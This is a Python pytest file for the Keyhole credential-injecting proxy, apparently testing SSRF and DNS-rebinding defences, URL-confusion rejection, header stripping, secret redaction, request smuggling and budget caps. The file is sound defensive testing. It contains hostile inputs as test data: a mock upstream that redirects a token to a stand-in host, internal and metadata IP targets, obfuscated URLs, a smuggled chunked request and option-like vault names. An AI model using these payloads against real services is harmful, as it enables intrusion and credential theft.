"""Keyhole blind-proxy hardening: SSRF/DNS pinning, URL confusion, header hygiene, redaction of encoded and partial
secrets, fail-closed framing. Every test runs a real loopback upstream and a real Keyhole listener."""
from __future__ import annotations

import base64
import gzip
import http.client
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
import socket
import threading
from typing import Any

import pytest

from board import db, fleet_secrets, keyhole, resources

SECRET = "sk-live-Zq8Xv2Lm9Tr4Wp7Ka1Bn6Yc3Hd5Fg0Js"


class _CountingResolver(keyhole.SecretResolver):
    def __init__(self, value: str) -> None:
        super().__init__(environ={"UPSTREAM_KEY": value})
        self.calls = 0

    def resolve(self, secret_ref: str) -> fleet_secrets.Secret:
        self.calls += 1
        return super().resolve(secret_ref)


def _start_upstream() -> tuple[ThreadingHTTPServer, int, list[dict[str, Any]]]:
    """A hostile upstream: it echoes the injected credential back in every encoding a redactor might miss."""
    seen: list[dict[str, Any]] = []

    class _Hostile(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, format: str, *args: Any) -> None:
            return

        def _send(self, status: int, body: bytes, headers: list[tuple[str, str]] | None = None) -> None:
            self.send_response(status)
            for k, v in headers or []:
                self.send_header(k, v)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_GET(self) -> None:
            hdrs = {k.lower(): v for k, v in self.headers.items()}
            seen.append({"path": self.path, "headers": hdrs})
            token = (hdrs.get("authorization") or "").removeprefix("Bearer ")
            raw = token.encode()
            if self.path == "/encodings":
                blob = json.dumps({
                    # the whole request header, base64'd at an offset: the secret sits mid-stream, misaligned
                    "b64_misaligned": base64.b64encode(b"Authorization: Bearer " + raw).decode(),
                    "b64_urlsafe_nopad": base64.urlsafe_b64encode(b"xy" + raw).decode().rstrip("="),
                    "hex": raw.hex(),
                    "php_json": json.dumps(token + "/x").replace("/", "\\/"),
                    "prefix": token[:20] + "...",
                    "suffix": "..." + token[-14:],
                    "visible": "public-data",
                }).encode()
                self._send(200, blob, [("Content-Type", "application/json"), (f"X-{token[:16]}", "1")])
            elif self.path == "/reencoded":
                # a .NET-style echo: UTF-16 in both byte orders, an upper-cased copy and MIME base64
                blob = (b"le=" + token.encode("utf-16-le") + b";be=" + token.encode("utf-16-be")
                        + b";up=" + token.upper().encode() + b";mime=" + base64.encodebytes(raw) + b";visible=public-data")
                self._send(200, blob, [("Content-Type", "application/octet-stream")])
            elif self.path == "/redirect":
                self._send(302, b"", [("Location", f"https://evil.invalid/?k={token}")])
            elif self.path == "/te-gzip":
                body = gzip.compress(f"leak={token}".encode())
                self.send_response(200)
                self.send_header("Transfer-Encoding", "gzip")
                self.send_header("Connection", "close")
                self.end_headers()
                self.wfile.write(body)
                self.close_connection = True
            else:
                self._send(200, json.dumps({"ok": True}).encode(), [("Content-Type", "application/json")])

    srv = ThreadingHTTPServer(("127.0.0.1", 0), _Hostile)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, int(srv.server_address[1]), seen


def _board(tmp_path, upstream_port: int, *, allowed_hosts: list[str], uri: str = "", meta: dict | None = None,
           ref: str = "env://UPSTREAM_KEY"):
    st = db.SqliteBoardStore(tmp_path / "board.db")
    resources.upsert_resource(st, {
        "resource_id": "svc",
        "kind": "api_service",
        "name": "Hostile upstream",
        "uri": uri or f"http://127.0.0.1:{upstream_port}",
        "secret_ref": ref,
        "allowed_hosts": allowed_hosts,
        "meta": {"allow_insecure_http": True, **(meta or {})},
    })
    _, lease = resources.issue_grant(st, principal_id="worker-1", resource_id="svc")
    return st, lease


def _call(port: int, path: str, headers: dict[str, str]) -> tuple[int, dict[str, str], bytes]:
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=10)
    try:
        conn.request("GET", path, headers=headers)
        resp = conn.getresponse()
        return resp.status, {k.lower(): v for k, v in resp.getheaders()}, resp.read()
    finally:
        conn.close()


@pytest.mark.parametrize(
    ("resolved", "expect_code"),
    [
        (["169.254.169.254"], "ssrf_blocked_address"),        # cloud instance metadata
        (["0.0.0.0"], "ssrf_blocked_address"),  # noqa: S104 - an unspecified answer Keyhole must refuse
        (["10.0.0.7"], "ssrf_blocked_address"),               # RFC 1918
        (["100.101.102.103"], "ssrf_blocked_address"),        # Tailscale / CGNAT
        (["::ffff:127.0.0.1"], "ssrf_blocked_address"),       # IPv4-mapped loopback
        (["::ffff:169.254.169.254"], "ssrf_blocked_address"),
        (["fe80::1"], "ssrf_blocked_address"),
        (["fd00::1"], "ssrf_blocked_address"),
        (["93.184.216.34", "127.0.0.1"], "ssrf_blocked_address"),  # one bad answer poisons the set
        ([], "upstream_unresolvable"),
    ],
)
def test_keyhole_refuses_names_that_resolve_to_internal_addresses_before_touching_the_secret(
    tmp_path, resolved, expect_code
):
    st, lease = _board(tmp_path, 1, allowed_hosts=["api.vendor.test"], uri="https://api.vendor.test")
    resolver = _CountingResolver(SECRET)
    proxy = keyhole.KeyholeProxy(st, resolver, host_resolver=lambda _h, _p: list(resolved))
    with keyhole.KeyholeServer(proxy) as server:
        status, _, body = _call(server.port, "/svc/svc/v1/x", {"X-Keyhole-Lease": lease})
    assert status == 403
    assert json.loads(body)["error"] == expect_code
    assert resolver.calls == 0


def test_keyhole_connects_to_the_address_it_vetted_not_a_second_dns_answer(tmp_path):
    upstream, up_port, seen = _start_upstream()
    try:
        host = "pinned.invalid"  # .invalid never resolves: reaching the upstream proves the vetted IP was used
        st, lease = _board(
            tmp_path, up_port, allowed_hosts=[f"{host}:{up_port}"], uri=f"http://{host}:{up_port}",
            meta={"allow_private_network": True},
        )
        lookups: list[str] = []

        def rebinding_dns(name: str, _port: int) -> list[str]:
            lookups.append(name)
            return ["127.0.0.1"] if len(lookups) == 1 else ["169.254.169.254"]

        proxy = keyhole.KeyholeProxy(st, _CountingResolver(SECRET), host_resolver=rebinding_dns)
        with keyhole.KeyholeServer(proxy) as server:
            status, _, _ = _call(server.port, "/svc/svc/ok", {"X-Keyhole-Lease": lease})
        assert status == 200
        assert lookups == [host]
        assert seen[-1]["headers"]["host"] == f"{host}:{up_port}"
        assert seen[-1]["headers"]["authorization"] == f"Bearer {SECRET}"
    finally:
        upstream.shutdown()


def test_private_name_without_opt_in_and_loopback_name_mismatch_are_refused(tmp_path):
    st, lease = _board(tmp_path, 1, allowed_hosts=["localhost:8443"], uri="https://localhost:8443")
    proxy = keyhole.KeyholeProxy(st, _CountingResolver(SECRET), host_resolver=lambda _h, _p: ["93.184.216.34"])
    with keyhole.KeyholeServer(proxy) as server:
        status, _, body = _call(server.port, "/svc/svc/x", {"X-Keyhole-Lease": lease})
    assert status == 403 and json.loads(body)["error"] == "ssrf_blocked_address"


@pytest.mark.parametrize(
    "target",
    [
        "http://2130706433/x",                  # decimal IPv4
        "http://0x7f000001/x",                  # hex IPv4
        "http://0177.0.0.1/x",                  # octal IPv4
        "http://127.1/x",                       # short-form IPv4
        "https://api.vendor.test@evil.test/x",  # userinfo
        "https://api.vendor.test\\@evil.test/x",
        "https://api.vendor.test\\.evil.test/x",
        "https://аpi.vendor.test/x",            # Cyrillic a
        "https://[fe80::1%25eth0]/x",           # IPv6 zone id
        "https://api.vendor.test/v1/../admin",
        "https://api.vendor.test/v1/%2e%2e/admin",
        "https://api.vendor.test/x#frag",
        "https://api.vendor.test:0/x",
    ],
)
def test_keyhole_rejects_url_confusion_targets(target):
    with pytest.raises(ValueError):
        keyhole._validate_target_url(target)


def test_redirects_are_returned_not_followed_and_never_leak_the_secret(tmp_path):
    upstream, up_port, seen = _start_upstream()
    try:
        st, lease = _board(tmp_path, up_port, allowed_hosts=[f"127.0.0.1:{up_port}"])
        proxy = keyhole.KeyholeProxy(st, _CountingResolver(SECRET))
        with keyhole.KeyholeServer(proxy) as server:
            status, hdrs, _ = _call(server.port, "/svc/svc/redirect", {"X-Keyhole-Lease": lease})
        assert status == 302
        assert SECRET not in hdrs["location"] and keyhole.REDACTED in hdrs["location"]
        assert len(seen) == 1
    finally:
        upstream.shutdown()


def test_caller_routing_and_framing_headers_never_reach_the_upstream(tmp_path):
    upstream, up_port, seen = _start_upstream()
    try:
        st, lease = _board(tmp_path, up_port, allowed_hosts=[f"127.0.0.1:{up_port}"])
        proxy = keyhole.KeyholeProxy(st, _CountingResolver(SECRET))
        with keyhole.KeyholeServer(proxy) as server:
            status, _, _ = _call(server.port, "/svc/svc/ok", {
                "X-Keyhole-Lease": lease,
                "Host": "evil.test",
                "X-Forwarded-Host": "evil.test",
                "X-Forwarded-For": "10.0.0.1",
                "Forwarded": "for=10.0.0.1;host=evil.test",
                "X-HTTP-Method-Override": "DELETE",
                "Proxy-Authorization": "Basic Zm9vOmJhcg==",
                "X-Custom": "kept",
            })
        assert status == 200
        got = seen[-1]["headers"]
        assert got["host"] == f"127.0.0.1:{up_port}"
        for gone in ("x-forwarded-host", "x-forwarded-for", "forwarded", "x-http-method-override",
                     "proxy-authorization", "x-keyhole-lease"):
            assert gone not in got
        assert got["x-custom"] == "kept"
        assert got["authorization"] == f"Bearer {SECRET}"
    finally:
        upstream.shutdown()


def test_encoded_misaligned_and_partial_secret_echoes_are_redacted(tmp_path):
    upstream, up_port, _ = _start_upstream()
    try:
        st, lease = _board(tmp_path, up_port, allowed_hosts=[f"127.0.0.1:{up_port}"])
        proxy = keyhole.KeyholeProxy(st, _CountingResolver(SECRET))
        with keyhole.KeyholeServer(proxy) as server:
            status, hdrs, body = _call(server.port, "/svc/svc/encodings", {"X-Keyhole-Lease": lease})
        assert status == 200
        data = json.loads(body)
        assert data["visible"] == "public-data"
        blob = body.decode()
        raw = SECRET.encode()
        assert SECRET[:16].lower() not in " ".join(hdrs).lower()
        for leak in (
            base64.b64encode(b"Authorization: Bearer " + raw).decode(),
            base64.urlsafe_b64encode(b"xy" + raw).decode().rstrip("="),
            raw.hex(),
            SECRET[:20],
            SECRET[-14:],
        ):
            assert leak not in blob
        # nothing decodable back to the secret survives: re-decode the base64 fields and look again
        for field in ("b64_misaligned", "b64_urlsafe_nopad"):
            text = data[field]
            for chunk in text.split(keyhole.REDACTED):
                assert SECRET[:12] not in base64.b64decode(chunk + "===", altchars=b"-_", validate=False).decode(
                    "latin-1")
        assert SECRET[:12] not in data["php_json"].replace("\\/", "/")
    finally:
        upstream.shutdown()


def test_utf16_upper_cased_and_mime_base64_echoes_are_redacted(tmp_path):
    upstream, up_port, _ = _start_upstream()
    try:
        st, lease = _board(tmp_path, up_port, allowed_hosts=[f"127.0.0.1:{up_port}"])
        proxy = keyhole.KeyholeProxy(st, _CountingResolver(SECRET))
        with keyhole.KeyholeServer(proxy) as server:
            status, _, body = _call(server.port, "/svc/svc/reencoded", {"X-Keyhole-Lease": lease})
        assert status == 200
        assert b"visible=public-data" in body
        raw = SECRET.encode()
        for leak in (SECRET.encode("utf-16-le"), SECRET.encode("utf-16-be"), SECRET.upper().encode(),
                     base64.encodebytes(raw).split(b"\n")[0]):
            assert leak not in body
    finally:
        upstream.shutdown()


def test_unknown_response_transfer_coding_fails_closed(tmp_path):
    upstream, up_port, _ = _start_upstream()
    try:
        st, lease = _board(tmp_path, up_port, allowed_hosts=[f"127.0.0.1:{up_port}"])
        proxy = keyhole.KeyholeProxy(st, _CountingResolver(SECRET))
        with keyhole.KeyholeServer(proxy) as server:
            status, _, body = _call(server.port, "/svc/svc/te-gzip", {"X-Keyhole-Lease": lease})
        assert status == 502
        assert json.loads(body)["error"] == "upstream_encoding_error"
    finally:
        upstream.shutdown()


@pytest.mark.parametrize(("value", "code"), [
    ("multi\nline-secret-value-123", "invalid_injection_config"),
    ("s3Cr7", "secret_too_short"),
])
def test_uninjectable_secrets_are_refused_without_printing_them(tmp_path, capfd, value, code):
    upstream, up_port, seen = _start_upstream()
    try:
        st, lease = _board(tmp_path, up_port, allowed_hosts=[f"127.0.0.1:{up_port}"])
        resolver = keyhole.SecretResolver(environ={"UPSTREAM_KEY": value})
        proxy = keyhole.KeyholeProxy(st, resolver)
        with keyhole.KeyholeServer(proxy) as server:
            status, _, body = _call(server.port, "/svc/svc/ok", {"X-Keyhole-Lease": lease})
        assert status == 500 and json.loads(body)["error"] == code
        assert seen == []
        out, err = capfd.readouterr()
        assert value.strip() not in out + err and value.splitlines()[0] not in body.decode()
    finally:
        upstream.shutdown()


def test_chunked_request_bodies_are_refused_and_the_connection_closed(tmp_path):
    st, lease = _board(tmp_path, 1, allowed_hosts=["127.0.0.1:1"])
    proxy = keyhole.KeyholeProxy(st, _CountingResolver(SECRET))
    with keyhole.KeyholeServer(proxy) as server:
        with socket.create_connection(("127.0.0.1", server.port), timeout=5) as sock:
            smuggled = "GET /svc/svc/admin HTTP/1.1\r\nHost: x\r\n\r\n"
            sock.sendall((
                "POST /svc/svc/ok HTTP/1.1\r\nHost: x\r\n"
                f"X-Keyhole-Lease: {lease}\r\nTransfer-Encoding: chunked\r\n\r\n"
                f"{len(smuggled):x}\r\n{smuggled}\r\n0\r\n\r\n"
            ).encode())
            received = b""
            while chunk := sock.recv(65536):
                received += chunk
    assert received.startswith(b"HTTP/1.1 400")
    assert received.count(b"HTTP/1.1 ") == 1


@pytest.mark.parametrize("ref", ["akv://-debug/name", "akv://vault-ok/-help"])
def test_akv_names_that_az_would_read_as_options_are_refused(ref):
    calls: list[str] = []

    class _Vault:
        name = "vault"

        def get(self, secret_name: str) -> fleet_secrets.Secret:
            calls.append(secret_name)
            return fleet_secrets.Secret("never-returned-secret")

    resolver = keyhole.SecretResolver(vault_factory=lambda _v: _Vault())
    with pytest.raises((keyhole.SecretResolutionError, resources.ResourceValidationError)):
        resolver.resolve(ref)
    assert calls == []


def test_path_allowlists_are_case_sensitive_on_every_platform():
    assert resources._path_matches_patterns("/v1/models", ["/v1/models"])
    assert not resources._path_matches_patterns("/V1/Models", ["/v1/models"])
    assert not resources._path_matches_patterns("/v1/Admin/x", ["/v1/admin/*"])


def _metered_board(tmp_path, up_port: int, *, cost: float, cap: float | None, monthly: float | None = None):
    st = db.SqliteBoardStore(tmp_path / "board.db")
    resources.upsert_resource(st, {
        "resource_id": "metered",
        "kind": "api_service",
        "name": "Metered upstream",
        "uri": f"http://127.0.0.1:{up_port}",
        "secret_ref": "env://UPSTREAM_KEY",
        "allowed_hosts": [f"127.0.0.1:{up_port}"],
        "monthly_budget_eur": monthly,
        "meta": {"cost_per_request_eur": cost},
    })
    grant, lease = resources.issue_grant(st, principal_id="worker-1", resource_id="metered", budget_cap_eur=cap)
    return st, grant["grant_id"], lease


def test_keyhole_charges_the_declared_cost_and_stops_at_the_grant_cap(tmp_path):
    upstream, up_port, seen = _start_upstream()
    try:
        st, gid, lease = _metered_board(tmp_path, up_port, cost=0.1, cap=0.25)
        proxy = keyhole.KeyholeProxy(st, _CountingResolver(SECRET))
        with keyhole.KeyholeServer(proxy) as server:
            codes = [_call(server.port, "/svc/metered/ok", {"X-Keyhole-Lease": lease}) for _ in range(3)]
        assert [c[0] for c in codes] == [200, 200, 403]
        assert json.loads(codes[2][2])["error"] == "grant_budget_exhausted"
        assert len(seen) == 2
        assert st.get_resource_grant(gid)["spent_eur"] == pytest.approx(0.2)
        assert st.get_resource("metered")["current_spend_eur"] == pytest.approx(0.2)
    finally:
        upstream.shutdown()


def test_concurrent_requests_never_spend_past_the_cap_together(tmp_path):
    upstream, up_port, seen = _start_upstream()
    try:
        st, gid, lease = _metered_board(tmp_path, up_port, cost=0.1, cap=0.5)
        proxy = keyhole.KeyholeProxy(st, _CountingResolver(SECRET))
        results: list[int] = []
        lock = threading.Lock()
        with keyhole.KeyholeServer(proxy) as server:
            def hit() -> None:
                status, _, _ = _call(server.port, "/svc/metered/ok", {"X-Keyhole-Lease": lease})
                with lock:
                    results.append(status)

            workers = [threading.Thread(target=hit) for _ in range(20)]
            for w in workers:
                w.start()
            for w in workers:
                w.join(timeout=30)
        assert results.count(200) == 5 and results.count(403) == 15
        assert len(seen) == 5
        assert st.get_resource_grant(gid)["spent_eur"] == pytest.approx(0.5)
    finally:
        upstream.shutdown()


def test_resource_monthly_budget_is_charged_and_enforced(tmp_path):
    upstream, up_port, seen = _start_upstream()
    try:
        st, _, lease = _metered_board(tmp_path, up_port, cost=0.1, cap=None, monthly=0.15)
        proxy = keyhole.KeyholeProxy(st, _CountingResolver(SECRET))
        with keyhole.KeyholeServer(proxy) as server:
            first = _call(server.port, "/svc/metered/ok", {"X-Keyhole-Lease": lease})
            second = _call(server.port, "/svc/metered/ok", {"X-Keyhole-Lease": lease})
        assert first[0] == 200 and second[0] == 403
        assert len(seen) == 1
        assert st.get_resource("metered")["current_spend_eur"] == pytest.approx(0.1)
    finally:
        upstream.shutdown()


def test_atomic_charge_refuses_inactive_grants_and_overshoot(tmp_path):
    st, gid, _ = _metered_board(tmp_path, 1, cost=0.1, cap=0.3)
    assert st.charge_resource_grant(gid, 0.2) == ""
    assert st.charge_resource_grant(gid, 0.2) == "grant_budget_exhausted"
    assert st.get_resource_grant(gid)["spent_eur"] == pytest.approx(0.2)
    st.revoke_resource_grant(gid)
    assert st.charge_resource_grant(gid, 0.01) == "grant_inactive"
    with pytest.raises(ValueError):
        st.charge_resource_grant(gid, -1.0)


@pytest.mark.parametrize("bad", [-0.5, "0.1", True, float("inf")])
def test_invalid_declared_cost_is_refused_when_the_resource_is_saved(tmp_path, bad):
    st = db.SqliteBoardStore(tmp_path / "board.db")
    with pytest.raises(resources.ResourceValidationError):
        resources.upsert_resource(st, {
            "resource_id": "bad-cost", "kind": "api_service", "name": "x", "uri": "https://api.vendor.test",
            "secret_ref": "env://UPSTREAM_KEY", "allowed_hosts": ["api.vendor.test"],
            "meta": {"cost_per_request_eur": bad},
        })


@pytest.mark.parametrize("scheme", ["akv", "openbao"])
@pytest.mark.parametrize("stage", ["factory", "read"])
def test_vault_failure_keeps_diagnostics_out_of_proxy_and_audits(tmp_path, scheme, stage):
    upstream, port, seen = _start_upstream()
    try:
        ref = f"{scheme}://test-vault/item"
        st, lease = _board(tmp_path, port, allowed_hosts=[f"127.0.0.1:{port}"], ref=ref)
        audit = tmp_path / "audit.jsonl"

        class Source:
            name = "test"

            def get(self, name):
                raise fleet_secrets.FleetSecretsError(SECRET)

        def factory(name):
            if stage == "factory":
                raise RuntimeError(SECRET)
            return Source()

        resolver = keyhole.SecretResolver(vault_factory=factory, openbao_factory=factory)
        with pytest.raises(keyhole.SecretResolutionError) as error:
            resolver.resolve(ref)
        assert SECRET not in str(error.value)
        proxy = keyhole.KeyholeProxy(st, resolver, audit_log_path=audit)
        with keyhole.KeyholeServer(proxy) as server:
            status, headers, body = _call(server.port, "/svc/svc/ok", {"X-Keyhole-Lease": lease})
        assert status == 502 and b"secret_resolution_failed" in body
        assert seen == []
        record = audit.read_text(encoding="utf-8")
        assert json.loads(record)["deny_reason"] == "secret_resolution_failed"
        events = json.dumps(st.list_audit_events(limit=10))
        assert "secret_resolution_failed" in events
        for value in (SECRET, lease):
            assert value not in str(headers) + body.decode() + record + events
    finally:
        upstream.shutdown()
        upstream.server_close()
